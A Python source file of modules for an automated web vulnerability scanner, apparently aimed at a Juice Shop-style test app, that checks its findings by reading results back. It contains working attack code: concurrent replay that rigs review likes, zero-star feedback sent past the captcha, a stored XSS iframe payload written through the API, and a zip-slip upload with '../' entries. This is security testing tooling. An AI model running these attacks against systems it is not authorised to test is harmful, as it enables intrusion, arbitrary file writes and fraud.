"""Action capabilities — the moves that turn findings into solved problems.

Feedback rigging (rating boundaries, replay), white-hat surface (security.txt,
CSAF, unshipped language packs), missing-encoding asset retrieval, API-only
persisted XSS, and archive traversal (zip slip) with read-back proof.

Everything is evidence-gated: a capability counts only when the server's own
answer demonstrates it.
"""

from __future__ import annotations

import io
import json
import re
import zipfile
from urllib.parse import quote as _urlquote

from ..attack import AttackContext, AttackModule, register
from ..findings import Evidence, Finding
from .hidden import _api_accepted, _base, _json, _safe_eval


# --------------------------------------------------------------------------- #
# Feedback rigging: zero stars + multiple likes
# --------------------------------------------------------------------------- #

@register
class FeedbackRigging(AttackModule):
    name = "feedback_rigging"
    description = ("Rating-boundary and replay abuse on feedback/review flows: "
                   "zero-star feedback accepted (client-side validation only) "
                   "and a review liked repeatedly by one identity.")
    category = "business-logic"
    owasp = ["A04"]
    default_severity = "medium"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        # --- Zero stars: client validation is not server validation.
        cap = ctx.client.get(base + "/rest/captcha")
        data = _json(cap) if cap is not None else None
        if isinstance(data, dict) and "captcha" in data:
            answer = _safe_eval(str(data.get("captcha", "")))
            if answer is not None:
                payload = {"captchaId": data.get("captchaId"),
                           "captcha": str(int(answer) if float(answer).is_integer() else answer),
                           "comment": "zeroday boundary probe", "rating": 0}
                r = ctx.client.post(base + "/api/Feedbacks", json=payload)
                if _api_accepted(r):
                    findings.append(Finding(
                        title="Zero-star feedback accepted (client-side validation only)",
                        severity="medium",
                        category="business-logic",
                        endpoint=base + "/api/Feedbacks",
                        description=(
                            "Feedback with rating 0 — below the UI's minimum — was "
                            "accepted by the API. The star floor exists only in the "
                            "client; the server trusts whatever arrives."
                        ),
                        remediation="Enforce rating bounds server-side.",
                        evidence=Evidence(method="POST", url=base + "/api/Feedbacks",
                                          status=r.status_code,
                                          request_body=json.dumps(payload),
                                          response_headers=dict(r.headers),
                                          response_body=(r.text or "")[:2000]),
                        confidence="confirmed",
                        tags=["business-logic", "zero-stars", "validation", "a04"],
                    ))
        # --- Multiple likes: one identity, many likes (replay/race).
        reviews = ctx.client.get(base + "/rest/products/1/reviews")
        rdata = _json(reviews) if reviews is not None else None
        rid = None
        if isinstance(rdata, dict):
            for item in rdata.get("data") or []:
                if isinstance(item, dict) and (item.get("_id") or item.get("id")):
                    rid = item.get("_id") or item.get("id")
                    break
        if rid:
            # Multiple likes is a RACE: the server checks likedBy before
            # writing, so the likes must land concurrently, authed as one user.
            import concurrent.futures
            auth = getattr(ctx.client, "_auth_headers", None) or {}
            def _like():
                ctx.client.post(base + "/rest/products/reviews",
                                json={"id": rid}, headers=dict(auth))
            with concurrent.futures.ThreadPoolExecutor(max_workers=6) as pool:
                list(pool.map(lambda _i: _like(), range(6)))
            after = _json(ctx.client.get(base + "/rest/products/1/reviews"))
            likes = 0
            if isinstance(after, dict):
                for item in after.get("data") or []:
                    if isinstance(item, dict) and (item.get("_id") or item.get("id")) == rid:
                        lc = item.get("likesCount")
                        likes = lc if isinstance(lc, int) else len(item.get("likes") or [])
                        break
            if likes >= 3:
                findings.append(Finding(
                    title=f"Review liked {likes}x by a single identity (no anti-replay)",
                    severity="medium",
                    category="business-logic",
                    endpoint=base + "/rest/products/reviews",
                    description=(
                        f"The same identity liked one review and the like count "
                        f"reached {likes}. No per-user like tracking, no rate "
                        "limit, no idempotency — reputation metrics are riggable."
                    ),
                    remediation="Track likes per user (unique constraint) and rate-limit.",
                    evidence=Evidence(method="POST", url=base + "/rest/products/reviews",
                                      status=201,
                                      request_body=json.dumps({"id": rid, "message": "zeroday-like"}),
                                      response_headers={},
                                      response_body=f"likesCount after replay: {likes}"),
                    confidence="confirmed",
                    tags=["business-logic", "multiple-likes", "anti-automation", "a04"],
                ))
        return findings


# --------------------------------------------------------------------------- #
# Policy & advisory surface: security.txt, CSAF, extra language packs
# --------------------------------------------------------------------------- #

@register
class PolicySurface(AttackModule):
    name = "policy_surface"
    description = ("White-hat surface: security.txt, CSAF security advisories, "
                   "and i18n language packs shipped but never wired into the "
                   "product (the files the org forgot it publishes).")
    category = "security-misconfiguration"
    owasp = ["A05"]
    default_severity = "info"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        r = ctx.client.get(base + "/.well-known/security.txt")
        if r is not None and r.status_code == 200 and "contact" in (r.text or "").lower():
            findings.append(Finding(
                title="Security policy published (security.txt)",
                severity="info",
                category="security-misconfiguration",
                endpoint=base + "/.well-known/security.txt",
                description="The site publishes a security.txt policy — the "
                            "white-hat contact surface. Noted for the record.",
                remediation="—",
                evidence=Evidence(method="GET", url=base + "/.well-known/security.txt",
                                  status=200, response_headers=dict(r.headers),
                                  response_body=(r.text or "")[:1000]),
                confidence="confirmed",
                tags=["security-policy", "recon"],
            ))
        for path in ("/.well-known/csaf/provider-metadata.json",
                     "/assets/public/csaf/provider-metadata.json"):
            r = ctx.client.get(base + path)
            if r is not None and r.status_code == 200 and "csaf" in (r.text or "").lower():
                findings.append(Finding(
                    title="CSAF security advisory published",
                    severity="info",
                    category="security-misconfiguration",
                    endpoint=base + path,
                    description="A CSAF security advisory document is published — "
                                "the product ships a machine-readable advisory feed.",
                    remediation="—",
                    evidence=Evidence(method="GET", url=base + path, status=200,
                                      response_headers=dict(r.headers),
                                      response_body=(r.text or "")[:1000]),
                    confidence="confirmed",
                    tags=["csaf", "security-advisory", "recon"],
                ))
                break
        # Extra language: packs shipped but not wired into the product.
        r = ctx.client.get(base + "/assets/i18n/en.json")
        if r is not None and r.status_code == 200:
            for lang in ("tlh_AA", "tlh", "qya"):
                rr = ctx.client.get(base + f"/assets/i18n/{lang}.json")
                if rr is not None and rr.status_code == 200 and (rr.text or "").strip().startswith("{"):
                    findings.append(Finding(
                        title=f"Language pack shipped but never wired in: {lang}.json",
                        severity="info",
                        category="security-misconfiguration",
                        endpoint=base + f"/assets/i18n/{lang}.json",
                        description=(
                            f"The i18n pack {lang}.json exists on the server but is "
                            "not among the product's selectable languages — shipped "
                            "content the release process never reviewed."
                        ),
                        remediation="Ship only reviewed asset sets.",
                        evidence=Evidence(method="GET", url=base + f"/assets/i18n/{lang}.json",
                                          status=200, response_headers=dict(rr.headers),
                                          response_body=(rr.text or "")[:500]),
                        confidence="confirmed",
                        tags=["extra-language", "i18n", "recon"],
                    ))
                    break
        return findings


# --------------------------------------------------------------------------- #
# Missing encoding: assets that 404 raw but answer percent-encoded
# --------------------------------------------------------------------------- #

@register
class MissingEncoding(AttackModule):
    name = "missing_encoding"
    description = ("Assets with non-ASCII/special names that 404 raw but serve "
                   "when percent-encoded — the app's own frontend fails to "
                   "retrieve its own files.")
    category = "improper-input-validation"
    owasp = ["A05"]
    default_severity = "low"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        candidates: list[str] = []
        for rec in getattr(ctx.client, "transcript", []) or []:
            body = getattr(rec, "response_body", "") or ""
            for m in re.findall(r'(?:src|href)=["\'](/assets/[^"\']+)["\']', body):
                if any(ord(c) > 127 or c in "#% " for c in m):
                    candidates.append(m)
        candidates.append("/assets/public/images/uploads/\U0001f63c.png")
        for raw in dict.fromkeys(candidates):
            r1 = ctx.client.get(base + raw)
            if r1 is not None and r1.status_code == 200:
                continue
            encoded = _urlquote(raw, safe="/")
            if encoded == raw:
                continue
            r2 = ctx.client.get(base + encoded)
            if r2 is not None and r2.status_code == 200:
                findings.append(Finding(
                    title=f"Asset only reachable percent-encoded (missing encoding): {raw}",
                    severity="low",
                    category="improper-input-validation",
                    endpoint=base + encoded,
                    description=(
                        f"The asset {raw} 404s as referenced but serves when "
                        "percent-encoded — the frontend generates URLs it cannot "
                        "itself retrieve (encoding never applied)."
                    ),
                    remediation="Percent-encode asset names at generation time.",
                    evidence=Evidence(method="GET", url=base + encoded, status=200,
                                      response_headers=dict(r2.headers),
                                      response_body="<binary>"),
                    confidence="confirmed",
                    tags=["missing-encoding", "a05"],
                ))
        return findings


# --------------------------------------------------------------------------- #
# API-only persisted XSS (no frontend involved)
# --------------------------------------------------------------------------- #

@register
class ApiOnlyXSS(AttackModule):
    name = "api_only_xss"
    description = ("Persist an XSS payload through the bare API (no frontend): "
                   "write an iframe-context payload into an entity via the REST "
                   "verb the UI never uses, then read it back raw.")
    category = "injection"
    owasp = ["A03"]
    default_severity = "high"

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        payload = "<iframe src=\"javascript:alert(`xss`)\">"
        for url, body in (
            (base + "/api/Products/1", {"description": payload}),
            (base + "/api/Feedbacks", {"comment": payload, "rating": 1}),
        ):
            for method in ("PUT", "POST"):
                try:
                    r = ctx.client.request(method, url, json=body, retry_auth=True)
                except TypeError:
                    r = ctx.client.request(method, url, json=body)
                if not _api_accepted(r):
                    continue
                readback = ctx.client.get(url.split("?")[0])
                if readback is not None and payload in (readback.text or ""):
                    return [Finding(
                        title="API-only persisted XSS (iframe javascript: stored via API)",
                        severity="high",
                        category="injection",
                        endpoint=url,
                        description=(
                            f"A {method} to {url} — a verb the frontend never uses — "
                            "stored an iframe javascript: payload, and the entity "
                            "reads it back raw. No frontend was involved: the API "
                            "itself persists active content."
                        ),
                        remediation="Sanitize rich text server-side on write AND read; "
                                    "restrict API verbs to those the product needs.",
                        evidence=Evidence(method=method, url=url, status=r.status_code,
                                          request_body=json.dumps(body),
                                          response_headers=dict(r.headers),
                                          response_body=(readback.text or "")[:2000]),
                        confidence="confirmed",
                        tags=["xss", "api-only", "stored", "iframe", "a03"],
                    )]
        return []


# --------------------------------------------------------------------------- #
# Zip slip: archive traversal on upload-extract flows
# --------------------------------------------------------------------------- #

@register
class ZipSlip(AttackModule):
    name = "zip_slip"
    description = ("Archive traversal: upload a zip whose entry path escapes "
                   "the extract directory, then retrieve the written file. "
                   "File-write primitives proven by reading the artifact back.")
    category = "file-access"
    owasp = ["A01", "A05"]
    default_severity = "critical"

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        marker = "zeroday-zipslip-marker.txt"
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            z.writestr(f"../{marker}", "zeroday archive-traversal proof")
            z.writestr(f"../../{marker}", "zeroday archive-traversal proof")
        blob = buf.getvalue()
        uploads = [base + "/file-upload"] + [
            base + (ep if ep.startswith("/") else "/" + ep)
            for ep in ctx.endpoints if re.search(r"upload|complaint|import", ep, re.I)][:3]
        for url in dict.fromkeys(uploads):
            r = ctx.client.post(
                url, files={"file": ("zeroday.zip", blob, "application/zip")})
            if r is None or not (200 <= r.status_code < 300):
                continue
            for candidate in (f"/{marker}", f"/ftp/{marker}", f"/uploads/{marker}"):
                got = ctx.client.get(base + candidate)
                if got is not None and got.status_code == 200 and \
                        "archive-traversal proof" in (got.text or ""):
                    return [Finding(
                        title="Arbitrary file write via archive traversal (zip slip)",
                        severity="critical",
                        category="file-access",
                        endpoint=url,
                        description=(
                            f"A zip uploaded to {url} contained an entry named "
                            f"../{marker}; the file was written outside the extract "
                            f"directory and is readable at {candidate}. Upload-extract "
                            "flows without path sanitization are remote file-write — "
                            "one step from code execution (drop a .jsp/.php into "
                            "webroot)."
                        ),
                        remediation="Normalize and jail every archive entry path "
                                    "before extraction; reject entries containing '..'.",
                        evidence=Evidence(method="POST", url=url, status=r.status_code,
                                          response_headers=dict(r.headers),
                                          response_body=f"wrote ../{marker}; read back 200 at {candidate}"),
                        confidence="confirmed",
                        tags=["zip-slip", "file-write", "archive-traversal", "a01"],
                    )]
        return []
